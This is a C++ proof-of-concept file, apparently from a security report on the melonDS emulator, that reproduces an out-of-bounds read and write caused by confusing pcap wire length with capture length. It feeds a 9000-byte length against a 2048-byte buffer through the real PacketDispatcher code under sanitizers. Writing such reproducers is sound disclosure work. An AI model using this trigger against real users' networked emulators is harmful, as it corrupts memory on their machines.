// PoC: RIND-2026-008 — pcap wire-length/caplen confusion.
//
// Net_PCap::RXCallback (src/net/Net_PCap.cpp:430-438) forwards
// `header->len` — the on-wire length — while `data` only holds up to the
// 2048-byte snaplen that the adapter was opened with:
//
//     open_live(..., 2048, PCAP_OPENFLAG_PROMISCUOUS, ...)   // snaplen 2048
//     self.Callback(data, header->len);                      // wire length!
//
// The callback (main.cpp:99) does `net.RXEnqueue(data, len)`, which queues
// `len` bytes from the captured buffer. For any frame whose on-wire length
// exceeds 2048 (jumbo frame), the dispatcher memcpy reads far past the pcap
// packet buffer (OOB read at enqueue), and the later recvPacket() copies
// the full queued length into WifiAP::LANBuffer[2048] (OOB write).
//
// This PoC replays exactly that flow with the real PacketDispatcher code:
// a 2048-byte capture buffer, a "wire length" of 9000, as a jumbo frame on
// the local segment would produce.
//
// Build (from the repository root):
//   clang++ -std=c++17 -pthread -fsanitize=address,undefined -I melonDS/src \
//     poc/poc_pcap.cpp poc/platform_shim.cpp \
//     melonDS/src/net/PacketDispatcher.cpp build-asan/src/libcore.a \
//     build-asan/src/teakra/src/libteakra.a -o poc_pcap

#include "net/PacketDispatcher.h"

#include <cstdio>
#include <cstring>

using namespace melonDS;

int main()
{
    PacketDispatcher disp;
    disp.registerInstance(0);

    // what pcap hands the RX callback: at most `snaplen` (2048) captured bytes
    u8* captured = new u8[2048];
    memset(captured, 0x43, 2048);

    // what the jumbo frame's pcap header reports: on-wire length
    const int wirelen = 9000;   // > snaplen: caplen/wirelen confusion begins

    // RXCallback -> RXEnqueue -> PacketDispatcher::sendPacket:
    // queues 9000 bytes while only 2048 are captured -> OOB READ here.
    printf("poc_pcap: RXEnqueue(data=2048B capture, len=%d)\n", wirelen);
    disp.sendPacket(nullptr, 0, captured, wirelen, 16, 0xFFFF);

    // WifiAP::RecvPacket -> Net::RecvPacket -> recvPacket:
    // copies the full queued length into LANBuffer[2048] -> OOB WRITE here.
    u8* lanbuf = new u8[2048];  // same size as WifiAP::LANBuffer
    int ret = 0;
    disp.recvPacket(nullptr, nullptr, lanbuf, &ret, 0);
    printf("recvPacket returned %d\n", ret);

    printf("no crash -- not vulnerable\n");
    return 0;
}
